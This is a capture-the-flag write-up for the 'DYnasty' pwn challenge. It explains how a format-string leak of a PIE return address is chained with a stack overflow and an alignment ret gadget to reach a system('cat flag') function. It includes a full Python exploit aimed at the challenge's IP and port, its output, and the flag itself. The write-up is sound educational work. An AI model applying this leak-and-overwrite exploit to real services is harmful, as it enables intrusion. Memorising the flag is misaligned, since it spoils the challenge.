# DYnasty — How I Walked Past the Old-Guard Gatekeeper

**Challenge:** `pwn/DYnasty` (Shaastra)  
**Category:** Pwn / Format string + buffer overflow (ret2win)  
**Server:** `nc 34.100.195.217 5000`  
**Binary:** `DYnasty` (no source code provided)

```text
Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}
```

Decoded, the flag says: **“the north remembers every return address.”** After my first exploit attempt crashed silently because of a misaligned stack, that sentence felt less like a flag and more like the challenge author personally teasing me. Every return address really did matter in this one — including one extra `ret` I had not planned for.

---

## 1. Translating the description into code clues

Before opening the binary, I read the description slowly, because this author hid the whole vulnerability summary inside the story:

> *“An old-guard gatekeeper stands between you and the DYnasty vault. It echoes back who you claim to be, asks for one more word, and refuses to hand over anything else — and this time, there's no source code to hold your hand.”*

My translation, phrase by phrase:

| Phrase | What I expected in the code |
|---|---|
| “echoes back who you claim to be” | The program prints my input back to me — very likely `printf(input)`, i.e. a format-string bug |
| “asks for one more word” | A *second* input read after the first one |
| “refuses to hand over anything else” | No menu, no extra commands — just those two inputs and then it exits |
| “no source code to hold your hand” | I have to read assembly; only the binary is given |

The title was also a small joke I only appreciated later: the source file name embedded in the binary is `dynan.cpp`. DY-nasty, dynan — the author was clearly having fun. But puns aside, my working hypothesis was already set before I ran a single tool: **first input is probably printed unsafely, second input probably overflows something.**

## 2. First recon: strings, symbols, and protections

The binary was a 64-bit PIE executable and — happily for me — not stripped. `nm` showed readable symbols including `main()`, `vuln()`, and a suspiciously named function at `0x1169`:

```text
0000000000001169 T pf()
000000000000117f T vuln()
0000000000001203 T main
```

`strings` was even more revealing. Among the usual libc noise, three lines mattered:

```text
cat D_A_flag.txt
Enter input:
Enter input again:
```

So somewhere in this binary is a function that literally runs `cat D_A_flag.txt` through `system()`. That aligned perfectly with the flag being printed by the live service. My job was no longer “find a shell somehow” — it was simply “get execution to reach that function.”

Protections were what I expect from a deliberately designed teaching binary — PIE enabled (`Type: DYN`), so every address would be randomized per run, and a non-executable stack. PIE meant I could not just hardcode the address of that flag-printing function. I would have to leak an address first. Conveniently, my format-string hypothesis gave me exactly the tool to do that.

## 3. Reading `vuln()` in assembly

`main()` was trivial — it just called `vuln()` and returned. The interesting function was `vuln()`, and honestly it is one of the cleanest vulnerable programs I have reversed:

```asm
_Z4vulnv:                        ; vuln()
    push   rbp
    mov    rbp, rsp
    sub    rsp, 0x40             ; 64-byte stack frame

    printf("Enter input: ")
    scanf("%s", rbp-0x40)        ; input #1 -> buffer

    rdi = rbp-0x40
    printf(rdi)                  ; <-- INPUT USED AS THE FORMAT STRING

    putchar('\n')
    printf("Enter input again: ")
    scanf("%s", rbp-0x40)        ; input #2 -> SAME buffer

    leave
    ret
```

And right above it sat the function I had spotted in `nm`:

```asm
_Z2pfv:                          ; pf()
    push   rbp
    mov    rbp, rsp
    lea    rdi, [rip+...]         ; "cat D_A_flag.txt"
    call   system@plt
    pop    rbp
    ret
```

This confirmed everything:

1. **Bug #1 (format string):** the first `scanf` reads into a 64-byte buffer at `rbp-0x40`, and that buffer is then passed as the *format string itself* to `printf`. Anything I put in input #1 controls the formatting — including `%p` leaks.
2. **Bug #2 (overflow):** the second `scanf` writes into the *same* buffer with `%s` and no length limit. Whatever I send as input #2 happily runs past the end of the buffer, over the saved `rbp`, and into the saved return address — which `leave; ret` will then happily jump to.
3. **The goal:** `pf()` at offset `0x1169` already does `system("cat D_A_flag.txt")`. I do not need a shell, ROP chain, or libc leak. I only need to return to `pf()`.

The one obstacle was PIE. `pf`'s real address changes on every run. But bug #1 — the format string — was standing right there offering to leak it.

## 4. Finding the PIE leak with `%p` probing

Since `printf` is called with my buffer as its format, the `%p` specifiers in input #1 will dump whatever varargs and stack values `printf` can reach. My first probe was the classic marker pattern:

```text
AAAA.%p.%p.%p.%p.%p.%p.%p.%p...
```

The interesting part of the response was not the `AAAA` copies of my own input — I expected those, since my buffer sits on the stack where `printf` goes looking for its stack arguments. The interesting values came *after* my buffer's qwords:

```text
... 0x7ffd........ (a stack address)
... 0x........620c (ends in 20c)
... 0x7ffd........ (another stack address)
```

That middle value ending in `20c` made me stop. In `main()`'s disassembly, the call to `vuln()` is at `0x1207` and is 5 bytes long, so the return address pushed for `vuln()` is exactly **`0x120c`** within the binary. A leaked pointer whose low 12 bits are `0x20c` is a PIE-base-relative code pointer — specifically, the saved return address sitting on `vuln()`'s stack frame.

Switching to positional parameters confirmed the slot cleanly. `%14$p` gave a stack address (the saved `rbp` slot), and **`%15$p`** consistently gave the `...20c` value. So:

```text
PIE base = leak(%15$p) - 0x120c
pf()     = PIE base + 0x1169
```

That was all the address knowledge I needed. No libc leak, no partial-overwrite tricks — one leaked return address, and PIE ASLR was done.

One practical detail I checked before exploiting: both inputs are read with `scanf("%s")`, so neither payload may contain whitespace bytes. My format payload (`%15$p`) obviously had none. For the overflow payload, I verified before sending that none of the address bytes happened to be `0x09`–`0x0d` or `0x20`; on this run the addresses were clean, so the token would reach `scanf` intact.

## 5. Calculating the overflow offset

From the disassembly, the layout on `vuln()`'s stack is:

```text
rbp-0x40   buffer[64]        <- input #2 starts here
rbp+0x00   saved rbp         <- 8 bytes after the buffer
rbp+0x08   saved RIP         <- overwritten return address
```

So the distance from the start of the buffer to the saved return address is:

```text
0x40 (buffer) + 8 (saved rbp) = 72 bytes
```

My second input therefore had the classic shape:

```text
"A" * 72 + <new return address>
```

…and `leave; ret` would pop my supplied address into the instruction pointer.

## 6. My first attempt crashed — the alignment lesson

My first exploit was the textbook one: leak PIE, then send `72` bytes of padding followed by the address of `pf()`. The connection simply closed. No flag, no error message, nothing.

That empty response was the most instructive failure of the whole challenge. Returning directly to `pf()` leaves the stack misaligned by 8 bytes compared to a normal function call. Inside `pf()`, the very next thing that happens is `call system`, and glibc's `system`/libc code path uses aligned SSE moves (`movaps`) that fault on a misaligned stack. The process was dying *inside* the flag function, before it ever got to print anything.

The fix is the oldest trick in ret2win exploitation: put a single `ret` instruction **before** the target address. That extra `ret` consumes one stack slot and re-aligns everything to what `system` expects. Conveniently, `pf()`'s own epilogue contains a `ret` byte at offset `0x117e`, so I did not even need to hunt for a gadget in libc:

```text
"A" * 72 + pack(ret @ PIE+0x117e) + pack(pf @ PIE+0x1169)
```

Same leak, same offset — just one extra return address in front. This time the server answered with the flag. After being humbled by an empty connection, I found that very satisfying.

## 7. Final exploit

```python
import re
import socket
import struct

HOST = "34.100.195.217"
PORT = 5000
MAIN_RETURN_OFFSET = 0x120C   # saved RIP in vuln() points back into main here
PF_OFFSET = 0x1169            # pf(): system("cat D_A_flag.txt")
RET_OFFSET = 0x117E           # a plain `ret` byte in pf()'s epilogue
RIP_OFFSET = 72               # 0x40 buffer + 8 bytes of saved rbp


def read_until(sock, marker):
    data = b""
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            break
        data += chunk
    return data


def main():
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        s.settimeout(3)
        print(read_until(s, b"Enter input: ").decode(errors="ignore").strip())

        # 1) Format-string leak: %15$p is vuln()'s saved return address
        s.sendall(b"%15$p\n")
        leak_resp = read_until(s, b"again: ")
        print("leak:", leak_resp.decode(errors="ignore").strip())
        leak = int(re.search(rb"0x[0-9a-fA-F]+", leak_resp).group(0), 16)

        pie_base = leak - MAIN_RETURN_OFFSET
        ret_gadget = pie_base + RET_OFFSET
        pf = pie_base + PF_OFFSET
        print(f"PIE base={pie_base:#x}  ret={ret_gadget:#x}  pf={pf:#x}")

        # 2) Overflow the second input: padding + ret (alignment) + pf
        payload = b"A" * RIP_OFFSET + struct.pack("<Q", ret_gadget) + struct.pack("<Q", pf)
        s.sendall(payload + b"\n")

        response = b""
        try:
            while True:
                chunk = s.recv(4096)
                if not chunk:
                    break
                response += chunk
        except socket.timeout:
            pass
        print("response:", response.decode(errors="ignore").strip())

        flag = re.search(rb"Shaastra\{[^}]+\}", response)
        if flag:
            print("\nFlag:", flag.group(0).decode())


if __name__ == "__main__":
    main()
```

## 8. Verification run

A fresh execution of the script above produced:

```text
Enter input:
leak: 0x574d9e80620c
Enter input again:
PIE base=0x574d9e805000  ret=0x574d9e80617e  pf=0x574d9e806169
response: Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}

Flag: Shaastra{th3_n0rth_r3m3mb3rs_3v3ry_r3turn_4ddr3ss}
```

A new PIE base on every run, the same flag every time — exactly what a correct leak-then-return exploit should look like.

## 9. What this challenge taught me

1. **The story is a spec sheet.** “Echoes back who you claim to be” and “asks for one more word” were not flavour text — they were a precise description of `printf(input)` followed by a second `scanf`. Reading the description as a vulnerability hint saved me from wasting time looking for bugs that were never there.
2. **Two small bugs can be one exploit.** Neither bug alone solves this challenge: the format string only leaks, and the overflow alone cannot guess a PIE address. Chained together — leak first, return second — they are a complete ret2win. The program asking for input *twice into the same buffer* is the whole design.
3. **Recognizing a leaked pointer is a skill.** The moment I saw a value ending in `20c`, I matched it against the return address in `main()`. In format-string exploitation, the values are all there; knowing *which* one is code, stack, or your own input is the actual work.
4. **An empty response is also a result.** My plain ret-to-`pf` attempt did not fail randomly — it crashed on stack alignment inside `system()`. Adding a single `ret` gadget before the target is a one-address fix, and the flag's joke about remembering *every* return address turned out to be a warning I should have heeded the first time.

In the end, the old-guard gatekeeper was not defeated by a clever password. He was defeated by his own echo: he repeated my first word back to me, leaked his own address in the process, and then trusted my second word all the way into his return register.
